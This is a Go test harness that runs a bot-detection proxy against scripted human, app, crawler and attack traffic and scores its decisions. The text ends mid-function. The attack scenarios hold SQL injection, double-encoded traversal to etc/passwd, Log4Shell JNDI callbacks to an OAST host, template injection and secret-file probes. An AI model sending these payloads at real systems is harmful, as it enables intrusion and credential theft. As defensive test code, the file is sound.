// Command detection-lab runs a real VeilGate binary against a fixture app
// and scripted traffic, then checks every routing decision.
//
// It answers one question for a given binary + rule pack: are real people,
// apps and good bots let through, and are attackers challenged or tarpitted?
//
//	go build -o /tmp/vg/veilgate ./cmd/veilgate
//	go run ./cmd/detection-lab -veilgate /tmp/vg/veilgate -rules ./veilgate-rules
//
// The lab:
//  1. starts a fixture upstream (a single-page app with assets, a JSON API,
//     a blog, health checks and form endpoints),
//  2. writes a config (mode auto, tarpit 60 / challenge 30, persistence on,
//     127.0.0.1 as a trusted proxy so each scenario can present its own
//     client IP and HTTPS via X-Forwarded-For / X-Forwarded-Proto),
//  3. launches VeilGate and runs every scenario concurrently,
//  4. stops VeilGate with SIGTERM so the event store is flushed,
//  5. reads data/events.db and compares each scenario's peak decision and
//     signals against its expectation.
//
// Exit status is 1 when any scenario fails, so the lab can gate CI or act
// as a negative control (run it against an older binary and expect red).
package main

import (
	"context"
	"database/sql"
	"encoding/json"
	"flag"
	"fmt"
	"io"
	"net"
	"net/http"
	"os"
	"os/exec"
	"path/filepath"
	"sort"
	"strings"
	"sync"
	"syscall"
	"time"

	_ "modernc.org/sqlite"
)

func main() {
	bin := flag.String("veilgate", "", "path to the veilgate binary under test (required)")
	rulesDir := flag.String("rules", "./veilgate-rules", "rule pack directory")
	workDir := flag.String("work", "", "working directory (default: a new temp dir)")
	jsonOut := flag.String("json", "", "write the machine-readable report here")
	only := flag.String("only", "", "comma-separated scenario IDs to run (default: all)")
	keep := flag.Bool("keep", false, "keep the working directory (config, logs, events.db)")
	flag.Parse()
	if *bin == "" {
		fmt.Fprintln(os.Stderr, "detection-lab: -veilgate is required")
		os.Exit(2)
	}
	absBin, err := filepath.Abs(*bin)
	must(err)
	absRules, err := filepath.Abs(*rulesDir)
	must(err)

	dir := *workDir
	if dir == "" {
		dir, err = os.MkdirTemp("", "veilgate-lab-")
		must(err)
	}
	must(os.MkdirAll(filepath.Join(dir, "data"), 0o755))
	if !*keep && *workDir == "" {
		defer os.RemoveAll(dir)
	}

	scenarios := allScenarios()
	// B1 asserts verified_bot only when this machine can do the same
	// forward-confirmed reverse DNS VeilGate does; offline it's info-only.
	dnsOK := googlebotDNSWorks()
	for i := range scenarios {
		if scenarios[i].ID != "B1" {
			continue
		}
		if dnsOK {
			scenarios[i].Expect.WantSignals = append(scenarios[i].Expect.WantSignals, "verified_bot")
		} else {
			scenarios[i].Info = true
			scenarios[i].Note = "no DNS: cannot verify 66.249.66.1, so verified_bot is not asserted"
		}
	}
	if *only != "" {
		want := map[string]bool{}
		for _, id := range strings.Split(*only, ",") {
			want[strings.TrimSpace(id)] = true
		}
		var keep []Scenario
		for _, sc := range scenarios {
			if want[sc.ID] {
				keep = append(keep, sc)
			}
		}
		scenarios = keep
	}

	up := startFixture()
	defer up.Close()

	proxyAddr := freeAddr()
	metricsAddr := freeAddr()
	cfgPath := filepath.Join(dir, "veilgate.yaml")
	must(os.WriteFile(cfgPath, []byte(labConfig(proxyAddr, metricsAddr, fixtureURL, absRules)), 0o644))

	logPath := filepath.Join(dir, "veilgate.log")
	logF, err := os.Create(logPath)
	must(err)
	cmd := exec.Command(absBin, "-config", cfgPath)
	cmd.Dir = dir
	cmd.Stdout, cmd.Stderr = logF, logF
	cmd.Env = append(os.Environ(), "VEILGATE_SECRET=detection-lab-secret-0123456789abcdef")
	must(cmd.Start())
	if err := waitListening(proxyAddr, 20*time.Second); err != nil {
		_ = cmd.Process.Kill()
		logF.Close()
		tail, _ := os.ReadFile(logPath)
		fmt.Fprintf(os.Stderr, "veilgate did not start: %v\n--- log ---\n%s\n", err, lastLines(string(tail), 30))
		os.Exit(2)
	}

	base := "http://" + proxyAddr
	client := &http.Client{
		Timeout: 30 * time.Second,
		Transport: &http.Transport{
			DisableCompression:  true, // send each scenario's Accept-Encoding verbatim
			MaxIdleConnsPerHost: 64,
		},
		CheckRedirect: func(*http.Request, []*http.Request) error { return http.ErrUseLastResponse },
	}

	start := time.Now()
	var wg sync.WaitGroup
	for i := range scenarios {
		wg.Add(1)
		go func(sc *Scenario) {
			defer wg.Done()
			sc.Run(&Runner{base: base, client: client, sc: sc})
		}(&scenarios[i])
	}
	wg.Wait()
	elapsed := time.Since(start)

	_ = cmd.Process.Signal(syscall.SIGTERM)
	done := make(chan error, 1)
	go func() { done <- cmd.Wait() }()
	select {
	case <-done:
	case <-time.After(20 * time.Second):
		_ = cmd.Process.Kill()
		<-done
	}
	logF.Close()

	events, err := readEvents(filepath.Join(dir, "data", "events.db"))
	if err != nil {
		fmt.Fprintf(os.Stderr, "read events.db: %v\n", err)
		os.Exit(2)
	}
	rep := evaluate(scenarios, events)
	rep.Binary = absBin
	rep.Rules = absRules
	rep.WorkDir = dir
	rep.DurationSec = elapsed.Seconds()
	printReport(rep)
	if *jsonOut != "" {
		b, _ := json.MarshalIndent(rep, "", "  ")
		must(os.WriteFile(*jsonOut, b, 0o644))
	}
	if *keep {
		fmt.Printf("\nwork dir kept: %s\n", dir)
	}
	if rep.Failed > 0 {
		os.Exit(1)
	}
}

// ---------------------------------------------------------------------------
// Lab config

func labConfig(listen, metrics, upstream, rules string) string {
	return fmt.Sprintf(`listen: %q
upstream: %q
mode: "auto"
rules_dir: %q
persist:
  enabled: true
  path: "./data/events.db"
  retention_days: 1
  queue_size: 65536
detector:
  score_tarpit_threshold: 60
  score_challenge_threshold: 30
  window_seconds: 90
  trusted_ips: []
  # The lab sends every request from 127.0.0.1 and presents the scenario's
  # client IP and scheme in X-Forwarded-For / X-Forwarded-Proto.
  trusted_proxies: ["127.0.0.1/32", "::1/128"]
  probe_paths:
    - "/.git/config"
    - "/.env.backup"
    - "/admin-panel-v2"
tarpit:
  min_latency_ms: 1
  max_latency_ms: 5
  max_body_bytes: 65536
metrics:
  listen: %q
`, listen, upstream, rules, metrics)
}

// ---------------------------------------------------------------------------
// Fixture upstream: a small SPA-backed product.

var knownAPI = map[string]bool{
	"/api/me": true, "/api/orgs": true, "/api/projects": true, "/api/notifications": true,
	"/api/notifications/poll": true, "/api/settings": true, "/api/billing/plan": true,
	"/api/projects/42/members": true, "/api/feature-flags": true, "/api/search": true,
	"/api/audit-log": true, "/api/comments": true, "/api/templates/7": true,
	"/api/items": true, "/api/render": true, "/api/import": true,
}

func startFixture() *http.Server {
	mux := http.NewServeMux()
	mux.HandleFunc("/", func(w http.ResponseWriter, r *http.Request) {
		p := r.URL.Path
		_, _ = io.Copy(io.Discard, r.Body)
		switch {
		case p == "/" || p == "/dashboard" || strings.HasPrefix(p, "/blog/") || p == "/pricing" || p == "/docs":
			w.Header().Set("Content-Type", "text/html")
			fmt.Fprint(w, `<!doctype html><html><head><script src="/assets/app.js"></script></head><body>ok</body></html>`)
		case strings.HasPrefix(p, "/assets/") && strings.HasSuffix(p, ".js"):
			w.Header().Set("Content-Type", "application/javascript")
			fmt.Fprint(w, `fetch("/api/me");`)
		case strings.HasPrefix(p, "/assets/") || strings.HasPrefix(p, "/img/"):
			w.Header().Set("Content-Type", "application/octet-stream")
			fmt.Fprint(w, "asset")
		case p == "/robots.txt":
			fmt.Fprint(w, "User-agent: *\nAllow: /\n")
		case p == "/actuator/health" || p == "/healthz":
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprint(w, `{"status":"UP"}`)
		case p == "/download":
			fmt.Fprint(w, "file")
		case strings.HasPrefix(p, "/api/v1/feed/"):
			w.Header().Set("Content-Type", "application/json")
			fmt.Fprint(w, `{"items":[]}`)
		case knownAPI[p]:
			w.Header().Set("Content-Type", "application/json")
			if r.Method == http.MethodPost {
				w.WriteHeader(http.StatusCreated)
			}
			fmt.Fprint(w, `{"ok":true}`)
		default:
			http.NotFound(w, r)
		}
	})
	ln, err := net.Listen("tcp", "127.0.0.1:0")
	must(err)
	srv := &http.Server{Handler: mux}
	go func() { _ = srv.Serve(ln) }()
	srv.Addr = ln.Addr().String()
	fixtureURL = "http://" + srv.Addr
	return srv
}

var fixtureURL string

// ---------------------------------------------------------------------------
// Scenarios

// Expectation for one scenario, judged on the peak decision across all of
// its requests.
type Expect struct {
	// MaxDecision: the worst decision allowed ("real" or "challenge").
	MaxDecision string `json:"max_decision,omitempty"`
	// MinDecision: the decision the scenario must reach at least once
	// ("challenge" or "tarpit").
	MinDecision string `json:"min_decision,omitempty"`
	// WantSignals must each fire at least once.
	WantSignals []string `json:"want_signals,omitempty"`
	// ForbidSignals must never fire.
	ForbidSignals []string `json:"forbid_signals,omitempty"`
}

type Scenario struct {
	ID     string
	Kind   string // "human", "app", "bot", "attack"
	Title  string
	IPs    []string // client IPs the scenario uses (for grouping events)
	Expect Expect
	Run    func(*Runner)
	// Info marks a scenario whose result is reported but never fails the run
	// (e.g. needs live DNS).
	Info bool
	Note string

	stats *runStats // filled while the scenario runs
}

// runStats records what a scenario actually sent, so evaluation can tell a
// scenario that ran from one whose requests failed or went missing.
type runStats struct {
	mu     sync.Mutex
	sent   int
	errors []string
}

// Runner sends requests through VeilGate as a given client.
type Runner struct {
	base   string
	client *http.Client
	sc     *Scenario
}

type req struct {
	method, path, body string
	ip                 string
	https              bool
	hdr                map[string]string
	chunked            bool
}

func (rn *Runner) do(q req) int {
	var body io.Reader
	if q.body != "" {
		if q.chunked {
			body = io.MultiReader(strings.NewReader(q.body)) // unknown length → chunked
		} else {
			body = strings.NewReader(q.body)
		}
	}
	r, err := http.NewRequest(q.method, rn.base+q.path, body)
	if err != nil {
		rn.fail(err)
		return 0
	}
	if q.chunked {
		r.ContentLength = -1
	}
	for k, v := range q.hdr {
		r.Header.Set(k, v)
	}
	if _, ok := q.hdr["User-Agent"]; !ok {
		r.Header["User-Agent"] = []string{""} // Go would otherwise add its own UA
	}
	r.Header.Set("X-Forwarded-For", q.ip)
	if q.https {
		r.Header.Set("X-Forwarded-Proto", "https")
	} else {
		r.Header.Set("X-Forwarded-Proto", "http")
	}
	rn.sc.stats.mu.Lock()
	rn.sc.stats.sent++
	rn.sc.stats.mu.Unlock()
	resp, err := rn.client.Do(r)
	if err != nil {
		rn.fail(err)
		return 0
	}
	_, err = io.Copy(io.Discard, resp.Body)
	resp.Body.Close()
	if err != nil {
		rn.fail(fmt.Errorf("%s %s: reading body: %w", q.method, q.path, err))
	}
	return resp.StatusCode
}

func (rn *Runner) fail(err error) {
	rn.sc.stats.mu.Lock()
	rn.sc.stats.errors = append(rn.sc.stats.errors, err.Error())
	rn.sc.stats.mu.Unlock()
}

const (
	uaChrome    = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
	uaFirefox   = "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:133.0) Gecko/20100101 Firefox/133.0"
	uaSafari    = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.6 Safari/605.1.15"
	uaSafari163 = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.3 Safari/605.1.15"
	uaEdge      = "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36 Edg/131.0.0.0"
	uaGooglebot = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)"
	uaGPTBot    = "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko; compatible; GPTBot/1.2; +https://openai.com/gptbot)"
)

// browser returns headers a real browser sends for the given request kind.
// Over plain HTTP, browsers omit Sec-Fetch-* and don't advertise brotli.
func browser(ua, dest string, https bool, cookie bool) map[string]string {
	h := map[string]string{
		"User-Agent":      ua,
		"Accept-Language": "en-US,en;q=0.9",
		"Accept":          "*/*",
	}
	safariOld := strings.Contains(ua, "Version/16.3")
	if https {
		h["Accept-Encoding"] = "gzip, deflate, br, zstd"
		if !safariOld {
			mode := "cors"
			site := "same-origin"
			switch dest {
			case "document":
				mode, site = "navigate", "none"
			case "image", "style", "font":
				mode = "no-cors"
			}
			h["Sec-Fetch-Dest"] = dest
			h["Sec-Fetch-Mode"] = mode
			h["Sec-Fetch-Site"] = site
		}
		if strings.Contains(ua, "Chrome/") {
			h["Sec-Ch-Ua"] = `"Chromium";v="131", "Not_A Brand";v="24"`
			h["Sec-Ch-Ua-Mobile"] = "?0"
			h["Sec-Ch-Ua-Platform"] = `"Windows"`
		}
	} else {
		h["Accept-Encoding"] = "gzip, deflate"
	}
	if dest == "document" {
		h["Accept"] = "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8"
		h["Upgrade-Insecure-Requests"] = "1"
	}
	if dest == "empty" {
		h["Accept"] = "application/json"
	}
	if cookie {
		h["Cookie"] = "sid=lab-session-1"
	}
	return h
}

// spaVisit is one realistic visit to a single-page app: navigation, ~45
// assets, a missing favicon, 10 API calls (PostgREST-style select= and a
// search term with an apostrophe), then a few notification polls.
func spaVisit(rn *Runner, ip, ua string, https bool, polls int) {
	rn.do(req{method: "GET", path: "/dashboard", ip: ip, https: https, hdr: browser(ua, "document", https, true)})
	for i := 0; i < 30; i++ {
		rn.do(req{method: "GET", path: fmt.Sprintf("/assets/chunk-%04x.js", i*7919), ip: ip, https: https, hdr: browser(ua, "script", https, true)})
	}
	for i := 0; i < 6; i++ {
		rn.do(req{method: "GET", path: fmt.Sprintf("/assets/style-%d.css", i), ip: ip, https: https, hdr: browser(ua, "style", https, true)})
	}
	for i := 0; i < 10; i++ {
		rn.do(req{method: "GET", path: fmt.Sprintf("/img/product-%d.webp", i), ip: ip, https: https, hdr: browser(ua, "image", https, true)})
	}
	rn.do(req{method: "GET", path: "/favicon.ico", ip: ip, https: https, hdr: browser(ua, "image", https, true)})
	for _, p := range []string{
		"/api/me", "/api/orgs", "/api/projects?select=id,name,owner&order=created_at.desc",
		"/api/notifications?limit=20", "/api/settings", "/api/billing/plan",
		"/api/projects/42/members?select=user_id,role", "/api/feature-flags",
		"/api/search?q=it%27s+or+nothing", "/api/audit-log?page=2",
	} {
		rn.do(req{method: "GET", path: p, ip: ip, https: https, hdr: browser(ua, "empty", https, true)})
	}
	for i := 0; i < polls; i++ {
		time.Sleep(1600 * time.Millisecond)
		rn.do(req{method: "GET", path: "/api/notifications/poll", ip: ip, https: https, hdr: browser(ua, "empty", https, true)})
	}
}

func allScenarios() []Scenario {
	var s []Scenario
	add := func(sc Scenario) {
		sc.stats = &runStats{}
		s = append(s, sc)
	}

	// ---------------- People ----------------
	add(Scenario{ID: "H1", Kind: "human", Title: "Chrome on HTTPS: full single-page-app visit with API calls and polling",
		IPs: []string{"203.0.113.10"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) { spaVisit(rn, "203.0.113.10", uaChrome, true, 7) }})
	add(Scenario{ID: "H2", Kind: "human", Title: "Chrome on plain HTTP (no Sec-Fetch, no brotli): same visit",
		IPs: []string{"203.0.113.11"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) { spaVisit(rn, "203.0.113.11", uaChrome, false, 0) }})
	add(Scenario{ID: "H3", Kind: "human", Title: "Safari 16.3 (sends no Sec-Fetch headers) on HTTPS",
		IPs: []string{"203.0.113.12"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) { spaVisit(rn, "203.0.113.12", uaSafari163, true, 0) }})
	add(Scenario{ID: "H4", Kind: "human", Title: "Four colleagues behind one office NAT IP open the site",
		IPs: []string{"198.51.100.50"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) {
			for _, ua := range []string{uaChrome, uaFirefox, uaSafari, uaEdge} {
				rn.do(req{method: "GET", path: "/", ip: "198.51.100.50", https: true, hdr: browser(ua, "document", true, false)})
				rn.do(req{method: "GET", path: "/assets/app.js", ip: "198.51.100.50", https: true, hdr: browser(ua, "script", true, false)})
			}
		}})
	add(Scenario{ID: "H5", Kind: "human", Title: "Forum post that discusses <script>, ../ and 'or' clauses",
		IPs: []string{"203.0.113.30"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) {
			h := browser(uaChrome, "empty", true, true)
			h["Content-Type"] = "application/json"
			rn.do(req{method: "POST", path: "/api/comments", ip: "203.0.113.30", https: true, hdr: h,
				body: `{"title":"How to sanitize input","body":"Never echo <script> tags back. Reject ../ in file names and avoid 'or' clauses built by string concat. Example: curl -X POST https://example.com"}`})
		}})
	add(Scenario{ID: "H6", Kind: "human", Title: "CMS editor saves an HTML email template (<!DOCTYPE ...>)",
		IPs: []string{"203.0.113.31"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) {
			h := browser(uaChrome, "empty", true, true)
			h["Content-Type"] = "application/json"
			rn.do(req{method: "POST", path: "/api/templates/7", ip: "203.0.113.31", https: true, hdr: h,
				body: `{"html":"<!DOCTYPE html><html><body><h1>Newsletter</h1><p>Hi!</p></body></html>"}`})
		}})
	visitors := make([]string, 30)
	for i := range visitors {
		visitors[i] = fmt.Sprintf("192.0.2.%d", 100+i)
	}
	add(Scenario{ID: "H7", Kind: "human", Title: "30 different Windows Chrome visitors in a few seconds (one page each)",
		IPs: visitors, Expect: Expect{MaxDecision: "real", ForbidSignals: []string{"ip_rotation_fleet"}},
		Run: func(rn *Runner) {
			for _, ip := range visitors {
				rn.do(req{method: "GET", path: "/", ip: ip, https: true, hdr: browser(uaChrome, "document", true, false)})
			}
		}})

	// ---------------- Apps and integrations ----------------
	add(Scenario{ID: "P1", Kind: "app", Title: "Android app (okhttp) with a bearer token, 15 API calls",
		IPs: []string{"198.51.100.20"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) {
			for i := 0; i < 15; i++ {
				rn.do(req{method: "GET", path: fmt.Sprintf("/api/v1/feed/%d", i), ip: "198.51.100.20", https: true,
					hdr: map[string]string{"User-Agent": "okhttp/4.12.0", "Accept-Encoding": "gzip", "Authorization": "Bearer eyJhbGciOiJIUzI1NiJ9.e30.x"}})
			}
		}})
	add(Scenario{ID: "P2", Kind: "app", Title: "Kubernetes liveness probe on /actuator/health from a private IP",
		IPs: []string{"10.0.0.5"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) {
			for i := 0; i < 6; i++ {
				rn.do(req{method: "GET", path: "/actuator/health", ip: "10.0.0.5", hdr: map[string]string{"User-Agent": "kube-probe/1.30", "Accept": "*/*"}})
			}
		}})

	// ---------------- Bots ----------------
	add(Scenario{ID: "B1", Kind: "bot", Title: "Googlebot from Google's network crawls 20 posts (live reverse DNS)",
		IPs: []string{"66.249.66.1"}, Expect: Expect{MaxDecision: "real"},
		Run: func(rn *Runner) {
			h := map[string]string{"User-Agent": uaGooglebot, "Accept-Encoding": "gzip, deflate, br", "Accept": "text/html"}
			rn.do(req{method: "GET", path: "/robots.txt", ip: "66.249.66.1", https: true, hdr: h})
			for i := 0; i < 20; i++ {
				time.Sleep(150 * time.Millisecond)
				rn.do(req{method: "GET", path: fmt.Sprintf("/blog/post-%d", i), ip: "66.249.66.1", https: true, hdr: h})
			}
		}})
	add(Scenario{ID: "B2", Kind: "bot", Title: "GPTBot (declared AI crawler) reads 12 pages",
		IPs: []string{"20.171.207.1"}, Expect: Expect{MaxDecision: "challenge"},
		Run: func(rn *Runner) {
			h := map[string]string{"User-Agent": uaGPTBot, "Accept-Encoding": "gzip, br", "Accept": "text/html"}
			for i := 0; i < 12; i++ {
				rn.do(req{method: "GET", path: fmt.Sprintf("/blog/post-%d", i), ip: "20.171.207.1", https: true, hdr: h})
			}
		}})

	// ---------------- Attacks ----------------
	add(Scenario{ID: "A1", Kind: "attack", Title: "sqlmap: UNION SELECT in a query parameter",
		IPs: []string{"198.51.100.61"}, Expect: Expect{MinDecision: "tarpit"},
		Run: func(rn *Runner) {
			rn.do(req{method: "GET", path: "/api/items?id=1%20UNION%20SELECT%20username,password%20FROM%20users--", ip: "198.51.100.61",
				hdr: map[string]string{"User-Agent": "sqlmap/1.8.2#stable (https://sqlmap.org)", "Accept": "*/*"}})
		}})
	add(Scenario{ID: "A2", Kind: "attack", Title: "SQL injection split with /**/ comments, full browser headers",
		IPs: []string{"198.51.100.62"}, Expect: Expect{MinDecision: "tarpit", WantSignals: []string{"injection_marker"}},
		Run: func(rn *Runner) {
			rn.do(req{method: "GET", path: "/api/items?id=1/**/UNION/**/SELECT/**/password/**/FROM/**/users", ip: "198.51.100.62", https: true,
				hdr: browser(uaChrome, "empty", true, true)})
		}})
	add(Scenario{ID: "A3", Kind: "attack", Title: "Double-encoded path traversal (%252e%252e%252f), full browser headers",
		IPs: []string{"198.51.100.63"}, Expect: Expect{MinDecision: "tarpit", WantSignals: []string{"injection_marker"}},
		Run: func(rn *Runner) {
			rn.do(req{method: "GET", path: "/download?f=%252e%252e%252f%252e%252e%252fetc%252fpasswd", ip: "198.51.100.63", https: true,
				hdr: browser(uaChrome, "empty", true, true)})
		}})
	add(Scenario{ID: "A4", Kind: "attack", Title: "Log4Shell + SSTI in a chunked JSON body (no Content-Length)",
		IPs: []string{"198.51.100.64"}, Expect: Expect{MinDecision: "tarpit", WantSignals: []string{"injection_marker"}},
		Run: func(rn *Runner) {
			h := browser(uaChrome, "empty", true, true)
			h["Content-Type"] = "application/json"
			rn.do(req{method: "POST", path: "/api/render", ip: "198.51.100.64", https: true, hdr: h, chunked: true,
				body: `{"tpl":"{{7*7}}","name":"${jndi:ldap://lab.oast.me/a}"}`})
		}})
	add(Scenario{ID: "A5", Kind: "attack", Title: "Log4Shell at the start of an oversized (70 KB) JSON body",
		IPs: []string{"198.51.100.65"}, Expect: Expect{MinDecision: "tarpit", WantSignals: []string{"injection_marker"}},
		Run: func(rn *Runner) {
			h := browser(uaChrome, "empty", true, true)
			h["Content-Type"] = "application/json"
			rn.do(req{method: "POST", path: "/api/import", ip: "198.51.100.65", https: true, hdr: h,
				body: `{"x":"${jndi:ldap://lab.oast.me/a}","pad":"` + strings.Repeat("A", 70*1024) + `"}`})
		}})
	add(Scenario{ID: "A12", Kind: "attack", Title: "Log4Shell placed after 70 KB of padding (beyond the 64 KB body scan)",
		IPs: []string{"198.51.100.240"}, Expect: Expect{MinDecision: "tarpit", WantSignals: []string{"injection_marker"}},
		Info: true, Note: "known limit: bodies are scanned only in their first 64 KB; reported, never fails the run",
		Run: func(rn *Runner) {
			h := browser(uaChrome, "empty", true, true)
			h["Content-Type"] = "application/json"
			rn.do(req{method: "POST", path: "/api/import", ip: "198.51.100.240", https: true, hdr: h,
				body: `{"pad":"` + strings.Repeat("A", 70*1024) + `","x":"${jndi:ldap://lab.oast.me/a}"}`})
		}})
	add(Scenario{ID: "A6", Kind: "attack", Title: "ffuf directory brute force: 60 guessed paths",
		IPs: []string{"198.51.100.66"}, Expect: Expect{MinDecision: "tarpit"},
		Run: func(rn *Runner) {
			for i := 0; i < 60; i++ {
				rn.do(req{method: "GET", path: fmt.Sprintf("/%s", wordlist[i%len(wordlist)]+fmt.Sprint(i)), ip: "198.51.100.66",
					hdr: map[string]string{"User-Agent": "Fuzz Faster U Fool v2.1.0", "Accept": "*/*"}})
			}
		}})
	ipv6 := make([]string, 40)
	for i := range ipv6 {
		ipv6[i] = fmt.Sprintf("2001:db8:77:1:%x::1", i+1)
	}
	add(Scenario{ID: "A7", Kind: "attack", Title: "Brute force with browser headers, new IPv6 address (same /64) per request",
		IPs: ipv6, Expect: Expect{MinDecision: "challenge", WantSignals: []string{"path_bruteforce"}},
		Run: func(rn *Runner) {
			for i, ip := range ipv6 {
				rn.do(req{method: "GET", path: fmt.Sprintf("/backup-%d.zip", i), ip: ip, https: true, hdr: browser(uaChrome, "document", true, false)})
			}
		}})
	add(Scenario{ID: "A8", Kind: "attack", Title: "Scanner wearing a Googlebot UA from a non-Google IP probes secrets",
		IPs: []string{"203.0.113.77"}, Expect: Expect{MinDecision: "tarpit"},
		Run: func(rn *Runner) {
			h := map[string]string{"User-Agent": uaGooglebot, "Accept": "*/*"}
			rn.do(req{method: "GET", path: "/", ip: "203.0.113.77", hdr: h})
			time.Sleep(1500 * time.Millisecond) // let the DNS check finish
			for _, p := range []string{"/.env", "/.git/config", "/config.php", "/.aws/credentials"} {
				rn.do(req{method: "GET", path: p, ip: "203.0.113.77", hdr: h})
			}
		}})
	add(Scenario{ID: "A9", Kind: "attack", Title: "Nuclei hits a honeypot path",
		IPs: []string{"198.51.100.69"}, Expect: Expect{MinDecision: "tarpit", WantSignals: []string{"honeypot_hit"}},
		Run: func(rn *Runner) {
			rn.do(req{method: "GET", path: "/.env.backup", ip: "198.51.100.69",
				hdr: map[string]string{"User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.114 Safari/537.36 nuclei", "Accept": "*/*"}})
		}})
	guesses := []string{"v2/orders", "users/list", "v2/keys", "accounts/export", "users/export", "billing/refund",
		"tokens", "team/invite", "v3/search", "uploads/sign", "files/presign", "reports/all"}
	add(Scenario{ID: "A10", Kind: "attack", Title: "Agent with full browser headers reads the JS bundle, then guesses 12 API routes (all 404)",
		IPs: []string{"198.51.100.70"}, Expect: Expect{MinDecision: "challenge", WantSignals: []string{"bundle_mining"}},
		Run: func(rn *Runner) {
			rn.do(req{method: "GET", path: "/assets/app.js", ip: "198.51.100.70", https: true, hdr: browser(uaChrome, "script", true, false)})
			for _, p := range guesses {
				rn.do(req{method: "GET", path: "/api/" + p, ip: "198.51.100.70", https: true, hdr: browser(uaChrome, "empty", true, false)})
			}
		}})
	add(Scenario{ID: "A11", Kind: "attack", Title: "python-requests script reads the JS bundle, then guesses API routes",
		IPs: []string{"198.51.100.71"}, Expect: Expect{MinDecision: "challenge"},
		Run: func(rn *Runner) {
			h := map[string]string{"User-Agent": "python-requests/2.32.3", "Accept": "*/*", "Accept-Encoding": "gzip, deflate"}
			rn.do(req{method: "GET", path: "/assets/app.js", ip: "198.51.100.71", hdr: h})
			for _, p := range guesses {
				rn.do(req{method: "GET", path: "/api/" + p, ip: "198.51.100.71", hdr: h})
			}
		}})
	return s
}

var wordlist = []string{"admin", "backup", "old", "test", "dev", "staging", "tmp", "private", "secret", "db", "sql", "dump", "conf", "logs", "upload"}

// ---------------------------------------------------------------------------
// Evaluation

type event struct {
	Client   string
	Path     string
	Score    int
	Signals  []string
	Decision string
}

func readEvents(path string) ([]event, error) {
	db, err := sql.Open("sqlite", "file:"+path+"?mode=ro")
	if err != nil {
		return nil, err
	}
	defer db.Close()
	rows, err := db.QueryContext(context.Background(), `SELECT client_id, path, score, signals_json, decision FROM events ORDER BY id`)
	if err != nil {
		return nil, err
	}
	defer rows.Close()
	var out []event
	for rows.Next() {
		var e event
		var sig string
		if err := rows.Scan(&e.Client, &e.Path, &e.Score, &sig, &e.Decision); err != nil {
			return nil, err
		}
		_ = json.Unmarshal([]byte(sig), &e.Signals)
		out = append(out, e)
	}
	return out, rows.Err()
}

var rank = map[string]int{"observe": 0, "real": 0, "challenge": 1, "tarpit": 2}

type Result struct {
	ID           string         `json:"id"`
	Kind         string         `json:"kind"`
	Title        string         `json:"title"`
	Requests     int            `json:"requests"`
	Sent         int            `json:"sent"`
	Errors       []string       `json:"errors,omitempty"`
	PeakScore    int            `json:"peak_score"`
	PeakDecision string         `json:"peak_decision"`
	Decisions    map[string]int `json:"decisions"`
	Signals      []string       `json:"signals"`
	Expect       Expect         `json:"expect"`
	Pass         bool           `json:"pass"`
	Info         bool           `json:"info,omitempty"`
	Problems     []string       `json:"problems,omitempty"`
	Note         string         `json:"note,omitempty"`
}

type Report struct {
	Binary      string   `json:"binary"`
	Rules       string   `json:"rules"`
	WorkDir     string   `json:"work_dir"`
	DurationSec float64  `json:"duration_sec"`
	Passed      int      `json:"passed"`
	Failed      int      `json:"failed"`
	Results     []Result `json:"results"`
}

func evaluate(scs []Scenario, events []event) Report {
	var rep Report
	for _, sc := range scs {
		ips := map[string]bool{}
		for _, ip := range sc.IPs {
			ips[ip] = true
		}
		res := Result{ID: sc.ID, Kind: sc.Kind, Title: sc.Title, Expect: sc.Expect, Decisions: map[string]int{}, Info: sc.Info, Note: sc.Note, PeakDecision: "real"}
		sigSet := map[string]bool{}
		for _, e := range events {
			if !ips[e.Client] {
				continue
			}
			res.Requests++
			res.Decisions[e.Decision]++
			if e.Score > res.PeakScore {
				res.PeakScore = e.Score
			}
			if rank[e.Decision] > rank[res.PeakDecision] {
				res.PeakDecision = e.Decision
			}
			for _, s := range e.Signals {
				sigSet[s] = true
			}
		}
		for s := range sigSet {
			res.Signals = append(res.Signals, s)
		}
		sort.Strings(res.Signals)

		if sc.stats != nil {
			sc.stats.mu.Lock()
			res.Sent = sc.stats.sent
			res.Errors = append([]string(nil), sc.stats.errors...)
			sc.stats.mu.Unlock()
		}
		if len(res.Errors) > 0 {
			res.Problems = append(res.Problems, fmt.Sprintf("%d request errors (first: %s)", len(res.Errors), res.Errors[0]))
		}
		if res.Requests == 0 {
			res.Problems = append(res.Problems, "no events recorded for this scenario")
		} else if sc.stats != nil && res.Requests != res.Sent {
			res.Problems = append(res.Problems, fmt.Sprintf("recorded %d events for %d requests sent", res.Requests, res.Sent))
		}
		if x := sc.Expect.MaxDecision; x != "" && rank[res.PeakDecision] > rank[x] {
			res.Problems = append(res.Problems, fmt.Sprintf("reached %s, allowed at most %s", res.PeakDecision, x))
		}
		if x := sc.Expect.MinDecision; x != "" && rank[res.PeakDecision] < rank[x] {
			res.Problems = append(res.Problems, fmt.Sprintf("peaked at %s, needed at least %s", res.PeakDecision, x))
		}
		for _, w := range sc.Expect.WantSignals {
			if !sigSet[w] {
				res.Problems = append(res.Problems, "missing signal "+w)
			}
		}
		for _, f := range sc.Expect.ForbidSignals {
